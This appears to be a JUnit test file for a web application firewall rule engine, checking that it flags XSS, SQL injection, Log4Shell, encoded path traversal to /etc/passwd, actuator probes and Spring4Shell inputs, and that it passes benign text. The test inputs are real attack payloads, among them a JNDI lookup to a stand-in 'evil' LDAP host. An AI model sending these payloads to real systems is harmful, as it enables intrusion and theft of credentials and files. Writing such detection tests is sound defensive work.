package com.omni.scaffolding.security.waf;

import org.junit.jupiter.api.Test;

import static org.assertj.core.api.Assertions.assertThat;

class WafRuleEngineTest {

    private final WafRuleEngine engine = new WafRuleEngine();

    @Test
    void blocksScriptTagInBody() {
        assertThat(engine.match("/api/system/notices", null, null, "{\"content\":\"<script>alert(1)</script>\"}"))
                .isPresent()
                .get()
                .extracting(WafMatch::ruleId)
                .isEqualTo("script.tag");
    }

    @Test
    void blocksUnionSelectInQuery() {
        assertThat(engine.match("/api/x", "q=1' union select username,password from users--", null, null))
                .isPresent()
                .get()
                .extracting(WafMatch::category)
                .isEqualTo("sql_injection");
    }

    @Test
    void blocksLog4ShellInHeader() {
        assertThat(engine.match("/api/x", null, "User-Agent=${jndi:ldap://evil/a}", null))
                .isPresent()
                .get()
                .extracting(WafMatch::ruleId)
                .asString()
                .containsAnyOf("rce.jndi", "cve.log4shell");
    }

    @Test
    void blocksPathTraversalEncoded() {
        assertThat(engine.match("/api/files/%2e%2e/%2e%2e/etc/passwd", null, null, null))
                .isPresent()
                .get()
                .extracting(WafMatch::category)
                .isEqualTo("path_traversal");
    }

    @Test
    void blocksActuatorEnvProbeOnUriOnly() {
        assertThat(engine.match("/actuator/env", null, null, null))
                .isPresent()
                .get()
                .extracting(WafMatch::ruleId)
                .isEqualTo("cve.actuator_env");
    }

    @Test
    void doesNotBlockBenignSelectWordInBody() {
        assertThat(engine.match(
                        "/api/system/notices",
                        null,
                        null,
                        "{\"title\":\"Please select a role\",\"content\":\"normal text\"}"))
                .isEmpty();
    }

    @Test
    void doesNotBlockMentionOfActuatorInBody() {
        assertThat(engine.match(
                        "/api/system/notices",
                        null,
                        null,
                        "{\"content\":\"check /actuator/env in docs\"}"))
                .isEmpty();
    }

    @Test
    void blocksSpring4ShellPayload() {
        assertThat(engine.match("/api/x", null, null, "class.module.classLoader.resources.context.parent.pipeline"))
                .isPresent()
                .get()
                .extracting(WafMatch::ruleId)
                .isEqualTo("cve.spring4shell");
    }
}
